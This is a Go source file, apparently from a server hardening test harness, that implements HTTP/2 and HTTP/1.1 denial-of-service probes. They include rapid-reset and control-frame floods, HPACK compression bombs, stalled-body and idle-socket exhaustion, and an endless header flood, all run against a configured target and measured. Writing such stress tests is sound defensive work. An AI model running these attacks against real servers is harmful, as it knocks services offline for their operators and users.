package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/http2"
)

const (
	floodBatch = 200
	// bombBytes needs HEADERS and 8 CONTINUATION frames. The entry, with its
	// 32 bytes of overhead, fills the default 4,096-byte dynamic table.
	bombBytes = 140_000
	bombName  = "x-bomb"
	bombValue = 4_096 - 32 - len(bombName)

	stallTick  = 5 * time.Second
	stallQuiet = 250 * time.Millisecond
	stallOpens = 5_000

	silentTCPSockets = 32
	silentTLSSockets = 8
	idleH2Conns      = 4
	http1LineBytes   = 8_192

	// bombEnd is how long a connection that must end may outlast the
	// verdict of its bomb's stream.
	bombEnd = 500 * time.Millisecond
)

// attack is the hostile half of a probe. window ends with the attack window,
// or earlier at a limit; settle leaves requests sent inside it time for their
// verdicts. A probe returns its own facts; these are common to all.
type attack struct {
	run     *hardeningRun
	window  context.Context
	settle  context.Context
	stop    context.CancelCauseFunc
	release func()
	budget  *dialBudget

	connections []map[string]any
	misdirected int
	dialErrors  []string

	// Set by stalled-bodies: while every slot was held, and after the last
	// stalled stream was released.
	held, released interval
}

var hardeningProbes = map[string]func(*attack) (map[string]any, error){
	"rapid-reset":         flood(rapidReset),
	"ping-flood":          flood(pingFlood),
	"settings-flood":      flood(settingsFlood),
	"priority-flood":      flood(priorityFlood),
	"window-update-flood": flood(windowUpdateFlood),
	"empty-data-flood":    flood(emptyDataFlood),
	"hpack-bomb":          bombs(repeatBomb(bombBytes), true),
	"hpack-bomb-frame":    bombs(repeatBomb(maxFrameSize), false),
	"hpack-integer":       bombs(integerBomb(bombBytes), true),
	"stalled-bodies":      stalledBodies,
	"idle-sockets":        idleSockets,
	"http1-head-flood":    http1HeadFlood,
}

func newAttack(run *hardeningRun, limited context.Context) *attack {
	length := seconds(run.config.AttackS)
	base, stop := context.WithCancelCause(limited)
	window, endWindow := context.WithTimeout(base, length)
	settle, endSettle := context.WithTimeout(limited, length+attackSettle)
	return &attack{
		run: run, window: window, settle: settle, stop: stop,
		release: func() { stop(nil); endWindow(); endSettle() },
		budget:  newDialBudget(attackMaxConnections, attackSpacing), connections: []map[string]any{},
	}
}

// stopped names the limit that ended the attack early, or nil.
func (a *attack) stopped() any {
	for _, limit := range []error{errRSSLimit, errDialLimit} {
		if errors.Is(context.Cause(a.window), limit) {
			return limit.Error()
		}
	}
	return nil
}

func (a *attack) facts() map[string]any {
	frames, bytes := uint64(0), uint64(0)
	for _, connection := range a.connections {
		if count, ok := connection["frames"].(uint64); ok {
			frames += count
		}
		bytes += connection["bytes"].(uint64)
	}
	if a.dialErrors == nil {
		a.dialErrors = []string{}
	}
	return map[string]any{
		"connections": a.connections, "frames": frames, "bytes": bytes,
		"misdirected_dials": a.misdirected, "dial_errors": a.dialErrors,
	}
}

// dial runs connect until it succeeds, recording each failure. It returns
// false when the window or the dial budget ends first.
func (a *attack) dial(connect func() (misdirected int, err error)) bool {
	for {
		misdirected, err := connect()
		a.misdirected += misdirected
		switch {
		case err == nil:
			return true
		case a.window.Err() != nil:
			return false
		case errors.Is(err, errDialLimit):
			a.stop(errDialLimit)
			return false
		}
		a.dialErrors = append(a.dialErrors, err.Error())
	}
}

func (a *attack) connect() *rawH2 {
	var conn *rawH2
	if !a.dial(func() (misdirected int, err error) {
		conn, misdirected, err = a.run.connectTo(a.window, a.run.attacked(), a.budget)
		return misdirected, err
	}) {
		return nil
	}
	return conn
}

// opening reports whether the attack may open its next connection.
func (a *attack) opening() bool {
	if a.window.Err() != nil {
		return false
	}
	deadline, _ := a.window.Deadline()
	if len(a.connections) > 0 && time.Until(deadline) < attackReopenMargin {
		<-a.window.Done()
		return false
	}
	return true
}

var errNoAttack = errors.New("no attack connection reached the attacked process")

// floodStep writes one batch of frames. The caller holds the write lock and
// flushes.
type floodStep func(c *rawH2) error

// flood keeps the attack window full: when the server ends the connection it
// records how, opens the next one and goes on.
func flood(start func(a *attack, facts map[string]any) floodStep) func(*attack) (map[string]any, error) {
	return func(a *attack) (map[string]any, error) {
		facts := map[string]any{}
		step := start(a, facts)
		for a.opening() {
			conn := a.connect()
			if conn == nil {
				break
			}
			release := context.AfterFunc(a.window, conn.abandon)
			for !conn.over() && a.window.Err() == nil {
				if conn.send(func() error { return step(conn) }) != nil {
					// The reader still holds whatever the server sent before it
					// closed, so let it meet the end first.
					select {
					case <-conn.ended:
					case <-time.After(time.Second):
					}
					break
				}
			}
			release()
			a.connections = append(a.connections, conn.describe(a.run))
		}
		if len(a.connections) == 0 {
			return nil, errNoAttack
		}
		return facts, nil
	}
}

// repeat makes a step of one frame, numbered from 1 over the whole attack.
func repeat(frame func(c *rawH2, n uint64) error) floodStep {
	n := uint64(0)
	return func(c *rawH2) error {
		for range floodBatch {
			n++
			c.frames++
			if err := frame(c, n); err != nil {
				return err
			}
		}
		return nil
	}
}

func rapidReset(a *attack, facts map[string]any) floodStep {
	block := requestBlock(a.run.attacked().address, unaryPath, 0)
	streams := uint64(0)
	facts["streams"] = &streams
	return repeat(func(c *rawH2, _ uint64) error {
		id := c.nextID
		c.nextID += 2
		streams++
		if err := c.headerFrames(id, block, true); err != nil {
			return err
		}
		return c.framer.WriteRSTStream(id, http2.ErrCodeCancel)
	})
}

func pingFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		var data [8]byte
		binary.BigEndian.PutUint64(data[:], n)
		return c.framer.WritePing(false, data)
	})
}

func settingsFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		return c.framer.WriteSettings(http2.Setting{ID: http2.SettingInitialWindowSize, Val: 65_535 + uint32(n%2)})
	})
}

func priorityFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, n uint64) error {
		// Odd ids far above the identifying call's stream, all idle.
		id := uint32(n%(1<<20))*2 + 1_001
		return c.framer.WritePriority(id, http2.PriorityParam{StreamDep: 0, Weight: 1})
	})
}

func windowUpdateFlood(*attack, map[string]any) floodStep {
	return repeat(func(c *rawH2, _ uint64) error { return c.framer.WriteWindowUpdate(0, 1) })
}

// emptyDataFlood keeps one request open per connection. When the server ends
// that request but not the connection, it opens the next one.
func emptyDataFlood(a *attack, facts map[string]any) floodStep {
	block := requestBlock(a.run.attacked().address, unaryPath, 0)
	ends := map[string]int{}
	facts["stream_ends"] = ends
	var owner *rawH2
	var stream *rawStream
	return repeat(func(c *rawH2, _ uint64) error {
		if owner == c {
			select {
			case <-stream.done:
				result := stream.result(unaryPath)
				ends[strings.TrimSpace(result.outcome+" "+result.code)]++
				stream = nil
			default:
			}
		}
		if owner != c || stream == nil {
			owner, stream = c, c.register()
			if err := c.headerFrames(stream.id, block, false); err != nil {
				return err
			}
		}
		return c.framer.WriteData(stream.id, false, nil)
	})
}

// bombBlock encodes one hostile header block for a request.
type bombBlock func(address, path string) []byte

// repeatBomb inserts one entry that fills the dynamic table, then refers to it
// with one byte per copy until the block has size bytes.
func repeatBomb(size int) bombBlock {
	return func(address, path string) []byte {
		block := bytes.NewBuffer(requestBlock(address, path, 0))
		block.WriteByte(0x40) // literal with incremental indexing, new name
		for _, text := range []string{bombName, strings.Repeat("b", bombValue)} {
			writeHPACKLength(block, len(text))
			block.WriteString(text)
		}
		// The newest dynamic entry has index 62.
		block.Write(bytes.Repeat([]byte{0x80 | 62}, size-block.Len()))
		return block.Bytes()
	}
}

// integerBomb ends a request's fields with an indexed field whose integer
// continues in every further byte and never ends. A decoder without a bound
// shifts an ever larger number for each of them.
func integerBomb(size int) bombBlock {
	return func(address, path string) []byte {
		block := requestBlock(address, path, 0)
		return append(block, bytes.Repeat([]byte{0xff}, size-len(block))...)
	}
}

// writeHPACKLength writes an RFC 7541 §5.1 integer with a 7-bit prefix, for a
// string that is not Huffman coded.
func writeHPACKLength(block *bytes.Buffer, length int) {
	if length < 127 {
		block.WriteByte(byte(length))
		return
	}
	block.WriteByte(127)
	length -= 127
	for ; length >= 128; length >>= 7 {
		block.WriteByte(byte(length&127) | 128)
	}
	block.WriteByte(byte(length))
}

// bombs sends one bomb a second, waits for its verdict and then makes a
// normal call. A bomb that must end its connection gets a connection of its
// own, and the call uses the next one. Otherwise every bomb and call share a
// connection while it lasts.
func bombs(block bombBlock, ends bool) func(*attack) (map[string]any, error) {
	return func(a *attack) (map[string]any, error) { return sendBombs(a, block, ends) }
}

func sendBombs(a *attack, block bombBlock, ends bool) (map[string]any, error) {
	address := a.run.attacked().address
	bombs := []map[string]any{}
	var conn *rawH2
	closeConn := func() (facts map[string]any) {
		if conn != nil {
			facts = conn.describe(a.run)
			a.connections = append(a.connections, facts)
			conn = nil
		}
		return facts
	}
	size := 0
	start := time.Now()
	for n := 0; a.window.Err() == nil; n++ {
		if conn != nil && conn.retired() {
			closeConn()
		}
		if conn == nil {
			if conn = a.connect(); conn == nil {
				break
			}
		}
		release := context.AfterFunc(a.settle, conn.abandon)
		path := []string{unaryPath, fallbackPath}[n%2]
		bomb := map[string]any{"path": path, "sent_ms": a.run.sinceAttack(monotonic()), "follow_up": nil}
		bombs = append(bombs, bomb)
		data := block(address, path)
		size = len(data)
		stream, err := conn.open(data, nil, true)
		if err == nil {
			select {
			case <-stream.done:
			case <-a.settle.Done():
				conn.finish(stream.id, endTimeout, 0, monotonic())
			}
			<-stream.done
			verdict := stream.result(path)
			bomb["verdict"], bomb["code"], bomb["status"] = verdict.outcome, verdict.code, verdict.status
			bomb["verdict_ms"] = milliseconds(verdict.end, verdict.start)
		} else {
			bomb["verdict"], bomb["code"], bomb["status"] = conn.lostOutcome(), "", 0
		}
		if ends {
			waited, cancel := context.WithTimeout(a.settle, bombEnd)
			select {
			case <-conn.ended:
			case <-waited.Done():
			}
			cancel()
			release()
			bomb["connection"] = closeConn()
			if a.settle.Err() == nil {
				next, misdirected, err := a.run.connectTo(a.settle, a.run.attacked(), a.budget)
				a.misdirected += misdirected
				if err != nil {
					a.dialErrors = append(a.dialErrors, err.Error())
					bomb["follow_up"] = map[string]any{"outcome": "no connection", "error": err.Error()}
				} else {
					conn = next
					release = context.AfterFunc(a.settle, conn.abandon)
				}
			}
		}
		if conn != nil && bomb["verdict"] != endTimeout && !conn.over() {
			follow := conn.call(a.settle, address, unaryPath)
			bomb["follow_up"] = map[string]any{
				"outcome": follow.outcome, "code": follow.code, "status": follow.status,
				"took_ms": milliseconds(follow.end, follow.start),
			}
		}
		release()
		pause(a.window, time.Until(start.Add(time.Duration(n+1)*time.Second)))
	}
	closeConn()
	if len(bombs) == 0 {
		return nil, errNoAttack
	}
	return map[string]any{"bombs": bombs, "block_bytes": size}, nil
}

// stalledBodies fills every admission slot of the attacked process with unary
// requests that never end, then sends each one byte every 5 seconds. A stream
// refused while the slots fill, because the sibling held one, is replaced;
// one released later is not.
func stalledBodies(a *attack) (map[string]any, error) {
	address, want, perConn := a.run.attacked().address, a.run.config.MaxRequests, a.run.config.MaxStreams
	if want < 1 || perConn < 1 {
		return nil, errors.New("stalled-bodies needs the request and stream limits")
	}
	var conns []*rawH2
	defer func() {
		for _, conn := range conns {
			a.connections = append(a.connections, conn.describe(a.run))
		}
	}()
	for len(conns)*perConn < want {
		conn := a.connect()
		if conn == nil {
			return nil, errNoAttack
		}
		conns = append(conns, conn)
	}

	type slot struct {
		conn   *rawH2
		stream *rawStream
	}
	block := requestBlock(address, unaryPath, 0)
	slots := make([]slot, want)
	opened, refused := 0, map[string]int{}
	open := func(index int) {
		conn := conns[index/perConn]
		stream, _ := conn.open(block, nil, false)
		slots[index] = slot{conn, stream}
		opened++
	}
	for index := range slots {
		open(index)
	}
	full := uint64(0)
	for last := monotonic(); a.window.Err() == nil && opened < stallOpens; pause(a.window, 5*time.Millisecond) {
		for index := range slots {
			select {
			case <-slots[index].stream.done:
				result := slots[index].stream.result(unaryPath)
				refused[strings.TrimSpace(result.outcome+" "+result.code)]++
				open(index)
				last = monotonic()
			default:
			}
		}
		if monotonic()-last > uint64(stallQuiet) {
			full = monotonic()
			break
		}
	}
	for pause(a.window, stallTick) {
		for _, slot := range slots {
			select {
			case <-slot.stream.done:
			default:
				_ = slot.conn.send(func() error {
					slot.conn.frames++
					return slot.conn.framer.WriteData(slot.stream.id, false, []byte{0})
				})
			}
		}
	}

	attackEnd := monotonic()
	streams, held := make([]map[string]any, len(slots)), 0
	firstRelease, lastRelease := attackEnd, uint64(0)
	for index, slot := range slots {
		select {
		case <-slot.stream.done:
			result := slot.stream.result(unaryPath)
			firstRelease, lastRelease = min(firstRelease, result.end), max(lastRelease, result.end)
			streams[index] = map[string]any{
				"released_after_ms": milliseconds(result.end, result.start),
				"kind":              result.outcome, "code": result.code, "status": result.status,
			}
		default:
			held++
			streams[index] = map[string]any{"released_after_ms": nil, "kind": "held"}
		}
	}
	facts := map[string]any{
		"streams": streams, "opened": opened, "refused_while_filling": refused, "held_at_end": held, "full_ms": nil,
	}
	if full > 0 {
		facts["full_ms"] = a.run.sinceAttack(full)
		a.held = interval{full, firstRelease}
	}
	if held == 0 {
		a.released = interval{lastRelease, attackEnd + uint64(seconds(a.run.config.TailS))}
	}
	return facts, nil
}

// idleSockets opens sockets that never make progress and times how long the
// server keeps each. The HTTP/2 connections finish one request first, and
// their clock starts at its end.
func idleSockets(a *attack) (map[string]any, error) {
	address := a.run.attacked().address
	var mu sync.Mutex
	var waiting sync.WaitGroup
	sockets := []map[string]any{}
	watch := func(kind string, since uint64, wait func() (end string, at uint64)) {
		waiting.Go(func() {
			end, at := wait()
			socket := map[string]any{"kind": kind, "end": end, "closed_after_ms": nil}
			if a.window.Err() == nil {
				socket["closed_after_ms"] = milliseconds(at, since)
			} else {
				socket["end"] = "open"
			}
			mu.Lock()
			defer mu.Unlock()
			sockets = append(sockets, socket)
		})
	}
	for range idleH2Conns {
		conn := a.connect()
		if conn == nil {
			return nil, errNoAttack
		}
		since := monotonic()
		watch("http2", since, func() (string, uint64) {
			defer context.AfterFunc(a.window, conn.abandon)()
			<-conn.ended
			facts := conn.describe(a.run)
			mu.Lock()
			a.connections = append(a.connections, facts)
			mu.Unlock()
			return facts["end"].(string), conn.endedAt
		})
	}
	silent := func(kind string, count int, open func() (net.Conn, net.Conn, error)) error {
		for range count {
			since := monotonic()
			conn, socket, err := open()
			if err != nil {
				return err
			}
			watch(kind, since, func() (string, uint64) {
				defer context.AfterFunc(a.window, func() { socket.Close() })()
				_, err := io.Copy(io.Discard, conn)
				socket.Close()
				return describeClose(err), monotonic()
			})
		}
		return nil
	}
	err := silent("tcp", silentTCPSockets, func() (net.Conn, net.Conn, error) {
		conn, err := a.run.dialTCP(a.window, address)
		return conn, conn, err
	})
	if err == nil {
		err = silent("tls", silentTLSSockets, func() (net.Conn, net.Conn, error) {
			conn, err := a.run.dialTLS(a.window, address, http2.NextProtoTLS)
			if err != nil {
				return nil, nil, err
			}
			return conn, conn.NetConn(), nil
		})
	}
	if err != nil {
		a.stop(err)
	}
	<-a.window.Done()
	waiting.Wait()
	slices.SortStableFunc(sockets, func(a, b map[string]any) int {
		return strings.Compare(a["kind"].(string), b["kind"].(string))
	})
	return map[string]any{"sockets": sockets}, err
}

// http1HeadFlood writes a request head that never ends and stops once the
// response starts, which it reads meanwhile.
func http1HeadFlood(a *attack) (map[string]any, error) {
	facts := map[string]any{}
	for a.opening() {
		var conn *tls.Conn
		var reader *bufio.Reader
		opened := monotonic()
		if !a.dial(func() (misdirected int, err error) {
			opened = monotonic()
			conn, reader, misdirected, err = a.run.connectHTTP1(a.window, a.run.attacked(), a.budget)
			return misdirected, err
		}) {
			break
		}
		connection := floodHead(a, conn, reader)
		connection["opened_ms"] = a.run.sinceAttack(opened)
		a.connections = append(a.connections, connection)
	}
	if len(a.connections) == 0 {
		return nil, errNoAttack
	}
	return facts, nil
}

// connectHTTP1 is connectTo over HTTP/1.1: the pid comes from a finished
// fallback request, and the connection stays open for the next one.
func (r *hardeningRun) connectHTTP1(ctx context.Context, process *hardeningProcess, budget *dialBudget) (*tls.Conn, *bufio.Reader, int, error) {
	for misdirected := 0; ; misdirected++ {
		if err := budget.take(ctx); err != nil {
			return nil, nil, misdirected, err
		}
		conn, err := r.dialTLS(ctx, process.address, "http/1.1")
		if err != nil {
			return nil, nil, misdirected, err
		}
		_ = conn.SetDeadline(time.Now().Add(callDeadline))
		reader := bufio.NewReader(conn)
		fmt.Fprintf(conn, "GET %s HTTP/1.1\r\nhost: %s\r\n\r\n", fallbackPath, process.address)
		response, err := http.ReadResponse(reader, nil)
		var body []byte
		if err == nil {
			body, err = io.ReadAll(response.Body)
		}
		if err != nil {
			conn.NetConn().Close()
			return nil, nil, misdirected, err
		}
		if responsePID(fallbackPath, body) == process.pid {
			_ = conn.SetDeadline(time.Time{})
			return conn, reader, misdirected, nil
		}
		conn.NetConn().Close()
	}
}

func floodHead(a *attack, conn *tls.Conn, reader *bufio.Reader) map[string]any {
	var status atomic.Int64
	var abandoned atomic.Bool
	abandon := func() {
		abandoned.Store(true)
		conn.NetConn().Close()
	}
	answered, ended := make(chan struct{}), make(chan struct{})
	var closed bool
	var endedAt uint64
	var endErr error
	go func() {
		defer close(ended)
		response, err := http.ReadResponse(reader, nil)
		if err == nil {
			status.Store(int64(response.StatusCode))
		}
		close(answered)
		if err == nil {
			_, err = io.Copy(io.Discard, reader)
		}
		closed, endedAt, endErr = !abandoned.Load(), monotonic(), err
	}()
	defer context.AfterFunc(a.settle, abandon)()
	defer context.AfterFunc(a.window, func() {
		if status.Load() == 0 {
			abandon()
		}
	})()

	var written uint64
	flood := func(data []byte) bool {
		select {
		case <-answered:
			return false
		default:
		}
		n, err := conn.Write(data)
		written += uint64(n)
		return err == nil
	}
	line := []byte("x-flood: " + strings.Repeat("a", http1LineBytes-len("x-flood: \r\n")) + "\r\n")
	for going := flood([]byte("GET " + fallbackPath + " HTTP/1.1\r\n")); going; {
		going = flood(line)
	}
	// The server may close some time after its response.
	select {
	case <-ended:
	case <-time.After(attackSettle):
		abandon()
		<-ended
	}
	conn.NetConn().Close()
	facts := map[string]any{"status": status.Load(), "bytes": written, "closed": closed, "end": "open"}
	if closed {
		facts["end"], facts["ended_ms"] = describeClose(endErr), a.run.sinceAttack(endedAt)
	}
	return facts
}
